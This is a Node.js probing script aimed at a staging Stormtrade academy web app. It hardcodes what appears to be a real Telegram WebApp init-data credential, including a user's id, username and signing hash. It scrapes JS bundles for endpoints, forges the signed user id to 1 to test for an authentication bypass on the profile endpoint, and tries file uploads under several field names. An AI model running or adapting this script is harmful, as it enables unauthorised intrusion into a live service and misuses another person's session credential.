const ID = "query_id=AAGzIp0FAAAAALMinQUP8is1&user=%7B\"id\"%3A94184115%2C\"first_name\"%3A\"Andrey\"%2C\"last_name\"%3A\"\"%2C\"username\"%3A\"Andrey3160\"%2C\"language_code\"%3A\"en\"%2C\"is_premium\"%3Atrue%2C\"allows_write_to_pm\"%3Atrue%7D&auth_date=1723548093&hash=95df945b65e4ebd7f827643c449bb7c2904c2ea51e0e5c31ed914735a8f79ecf";
const H={'Init-Data':ID,'user-agent':'Mozilla/5.0','accept':'application/json'};
const B='https://academy.stage.stormtrade.dev';
const PNG=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
async function txt(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,400).replace(/\n/g,' '));return t;}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));return '';}}
async function up(tag,field,filename,blob,type,extra){try{const fd=new FormData();fd.append(field,new Blob([blob],{type:type}),filename);const r=await fetch(B+'/api/v1/share'+(extra||''),{method:'POST',headers:{'Init-Data':ID,'user-agent':'Mozilla/5.0'},body:fd});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,240).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
(async()=>{
 const idx=await txt('index',B+'/',{headers:{'user-agent':'Mozilla/5.0'}});
 const srcs=[...idx.matchAll(/src="([^"]+\.js)"/g)].map(m=>m[1]).slice(0,3);
 console.log('PROBE srcs',srcs.join(','));
 for(const s of srcs){const u=s.startsWith('http')?s:B+s; const j=await fetch(u,{headers:{'user-agent':'Mozilla/5.0'}}).then(r=>r.text()).catch(()=>''); const i=j.indexOf('share'); if(i>=0) console.log('PROBE JSCTX',u,'...',j.slice(Math.max(0,i-200),i+260).replace(/\n/g,' '));}
 await txt('course100',B+'/api/v1/courses/100',{headers:H});
 const tampered=ID.split('%22id%22%3A94184115').join('%22id%22%3A1');
 await txt('tampered',B+'/api/v1/profile',{headers:{'Init-Data':tampered,'user-agent':'Mozilla/5.0','accept':'application/json'}});
 for(const f of ['file','files','image','upload','photo']) await up('up_'+f,f,'kuro.png',PNG,'image/png');
 await up('up_q','file','kuro.png',PNG,'image/png','?type=image');
})();
